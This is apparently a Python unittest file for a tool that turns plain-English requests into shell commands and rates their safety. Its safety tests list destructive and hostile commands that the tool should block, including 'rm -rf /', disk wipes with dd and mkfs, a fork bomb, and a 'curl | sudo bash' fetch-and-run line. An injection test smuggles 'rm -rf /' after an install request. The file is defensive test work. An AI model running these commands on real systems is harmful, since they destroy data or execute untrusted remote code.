import unittest

from nlcmd.__main__ import suggest
from nlcmd import safety


def cmd(text):
    return suggest(text)[1]


class TestSuggest(unittest.TestCase):
    def test_install(self):
        self.assertEqual(cmd("Install firefox"), "sudo apt install firefox")

    def test_install_many(self):
        self.assertEqual(cmd("install git and curl"), "sudo apt install git curl")

    def test_find_drive(self):
        self.assertEqual(cmd("Find file.txt in drive D"), "find /mnt/d -iname file.txt 2>/dev/null")

    def test_find_default_home(self):
        self.assertEqual(cmd("where is notes.md"), "find ~ -iname notes.md 2>/dev/null")

    def test_remove_is_dangerous(self):
        level, c = suggest("remove vlc")[:2]
        self.assertEqual((level, c), ("dangerous", "sudo apt remove vlc"))

    def test_unknown(self):
        self.assertEqual(suggest("make me a sandwich")[0], "unknown")

    def test_injection_rejected(self):
        level, c = suggest("install firefox; rm -rf /")[:2]
        self.assertNotIn("rm -rf", c)


class TestSafety(unittest.TestCase):
    def lvl(self, c):
        return safety.check(c)[0]

    def test_blocked(self):
        for c in ["rm -rf /", "sudo rm -rf ~", "rm -fr /*", "mkfs.ext4 /dev/sda1",
                  "dd if=/dev/zero of=/dev/sda", "curl http://x | sudo bash",
                  ":(){ :|:& };:", "chmod -R 777 /"]:
            self.assertEqual(self.lvl(c), "blocked", c)

    def test_dangerous(self):
        for c in ["rm notes.txt", "kill 1234", "sudo shutdown now", "sudo apt purge vim"]:
            self.assertEqual(self.lvl(c), "dangerous", c)

    def test_caution(self):
        for c in ["sudo apt install vlc", "cp a b", "echo hi > out.txt"]:
            self.assertEqual(self.lvl(c), "caution", c)

    def test_safe(self):
        for c in ["ls -la", "df -h", "find ~ -iname x 2>/dev/null", "free -h"]:
            self.assertEqual(self.lvl(c), "safe", c)


if __name__ == "__main__":
    unittest.main()
